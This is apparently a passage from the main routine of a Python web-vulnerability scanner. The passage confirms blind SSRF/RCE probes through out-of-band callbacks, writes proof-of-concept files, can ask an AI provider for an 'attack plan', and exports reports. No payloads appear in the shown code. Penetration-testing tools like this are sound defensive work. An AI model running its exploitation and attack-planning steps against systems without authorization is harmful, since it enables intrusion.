                f["category"] = "rce" if crit else f.get("category", "ssrf")
                f["title"]    = f"CONFIRMED blind {cls} — OOB callback fired ({info['protocol']})"
                f["detail"]   = ("Out-of-band interaction received by the managed interactsh listener for "
                                 f"this exact injection. Protocol: {info['protocol']}; source address: "
                                 f"{info['remote'] or 'n/a'}. The target performed a server-side request to "
                                 "our callback driven by this parameter — the blind probe is proven, not a lead.")
                for k in ("_oob_marker", "_oob_class"):
                    f.pop(k, None)
                kept.append(f); confirmed += 1
            else:
                dropped += 1
        all_findings = kept
        OOB_SESSION.stop()
        OOB_SESSION = None
        msg = f"  OOB correlation: {confirmed} CONFIRMED, {dropped} unconfirmed probe(s) dropped"
        console.print(f"  [green]{msg}[/green]" if HAS_RICH and confirmed else msg)

    # Finalise
    all_findings = dedup_findings(all_findings)
    result.findings = all_findings
    result.passed   = all_passed
    # Attach exploitation plans + write PoC files (the whole point: make it reportable)
    if not args.no_exploit:
        attach_exploitation(result, domain, out_dir)
    result.summary  = {
        "total":    len(all_findings),
        "critical": sum(1 for f in all_findings if f.get("severity")=="Critical"),
        "high":     sum(1 for f in all_findings if f.get("severity")=="High"),
        "medium":   sum(1 for f in all_findings if f.get("severity")=="Medium"),
        "low":      sum(1 for f in all_findings if f.get("severity")=="Low"),
        "passed":   len(all_passed),
    }

    # Print
    if HAS_RICH: console.rule("[bold red]FINDINGS")
    else: print(f"\n{'='*55} FINDINGS")
    for f in sorted(all_findings, key=lambda x: SEV_ORDER.get(x.get("severity","Info"),4)):
        print_finding(f)

    # ASCII chart
    print_ascii_chart(all_findings)

    # ── AI triage / attack plan (optional) ───────────────────────────────────
    if args.ai_triage or args.ai_plan or args.ai_analyze:
        if args.ai_provider == "auto":
            provider, model = ai_detect_provider()
        else:
            provider = args.ai_provider
            model = args.ai_model or {"ollama":"llama3.2","groq":"llama-3.3-70b-versatile",
                                      "anthropic":os.environ.get("ANTHROPIC_MODEL","claude-sonnet-5-5")}.get(provider,"")
        if args.ai_model:
            model = args.ai_model
        if provider == "none":
            console.print("\n[yellow]⚠ AI triage requested but no provider found.[/yellow]\n"
                          "  Ollama: brew install ollama && ollama pull llama3.2 && ollama serve\n"
                          "  Groq:   export GROQ_API_KEY=gsk_...\n"
                          "  Claude: export ANTHROPIC_API_KEY=sk-ant-..." if HAS_RICH else
                          "\n⚠ AI triage requested but no provider found (set up Ollama/Groq/Anthropic).")
        else:
            if args.ai_triage:
                console.rule(f"[bold magenta]AI TRIAGE ({provider}/{model})") if HAS_RICH else print(f"\n=== AI TRIAGE ({provider}/{model})")
                vp, vm = ("", "") if args.no_ai_verify else ai_second_opinion(provider, model)
                if vp:
                    console.print(f"  [dim]cross-model verify: {vp}/{vm}[/dim]" if HAS_RICH
                                  else f"  cross-model verify: {vp}/{vm}")
                elif not args.no_ai_verify:
                    console.print("  [dim]cross-model verify: skipped (no second model available)[/dim]"
                                  if HAS_RICH else "  cross-model verify: skipped (no second model available)")
                result.ai_triage = run_ai_triage(all_findings, provider, model, args.ai_min_sev, vp, vm)
                confirmed = [t for t in result.ai_triage if t.get("decision") == "CONFIRMED"]
                verified = [t for t in confirmed if t.get("verify_verdict") == "UPHELD"]
                disputed = [t for t in result.ai_triage if t.get("decision") == "DISPUTED"]
                console.print(f"  ✅ Confirmed: {len(confirmed)}"
                              + (f" ([bold green]{len(verified)} cross-model verified[/bold green])" if vp and HAS_RICH
                                 else f" ({len(verified)} cross-model verified)" if vp else "")
                              + f" | ❌ Rejected: "
                              f"{sum(1 for t in result.ai_triage if t.get('decision')=='REJECTED')} | "
                              f"⚠ Likely-FP: {sum(1 for t in result.ai_triage if t.get('decision')=='LIKELY_FP')}"
                              + (f" | 🔴 Disputed: {len(disputed)}" if disputed else ""))
                for t in sorted(confirmed, key=lambda x: -x.get("cvss",0))[:5]:
                    console.print(f"    🎯 CVSS {t.get('cvss',0):.1f} — {t.get('report_title') or t.get('title','')[:60]}")
            if args.ai_plan:
                console.rule("[bold magenta]AI ATTACK PLAN") if HAS_RICH else print("\n=== AI ATTACK PLAN")
                result.ai_plan = ai_attack_plan(domain, all_findings, provider, model)
                console.print(result.ai_plan[:600])
            if args.ai_analyze:
                console.rule(f"[bold magenta]AI DEEP ANALYSIS ({provider}/{model})") if HAS_RICH else print(f"\n=== AI DEEP ANALYSIS ({provider}/{model})")
                console.print("  (reviewing the whole scan for gaps the scanner missed…)")
                result.ai_analysis = ai_deep_analysis(result, provider, model)
                console.print(result.ai_analysis[:900])

    s = result.summary
    if HAS_RICH:
        console.rule("[bold green]SUMMARY")
        console.print(f"  🔴 Critical:{s['critical']}  🟠 High:{s['high']}  🟡 Medium:{s['medium']}  🔵 Low:{s['low']}  ✅ Passed:{s['passed']}")
    else:
        print(f"\nSUMMARY: Critical={s['critical']} High={s['high']} Medium={s['medium']} Low={s['low']} Passed={s['passed']}")

    generate_markdown(result, md_path)
    console.print(f"\n📄 Markdown: {md_path}")
    if args.manual:
        mp = out_dir / f"{stem}_MANUAL.md"
        generate_manual_playbook(result, domain, base_url, scan_urls, tool_rows, mp)
        console.print(f"📄 Manual  : {mp}")
    if args.json:
        generate_json(result, jp)
        console.print(f"📄 JSON    : {jp}")
    if args.html:
        hp = out_dir / f"{stem}.html"
        generate_html(result, hp)
        console.print(f"📄 HTML    : {hp}")
    if args.sarif:
        sp = out_dir / f"{stem}.sarif"
        generate_sarif(result, sp)
        console.print(f"📄 SARIF   : {sp}")

    close_client()

if __name__ == "__main__":
    try:
        main()
    finally:
        close_client()
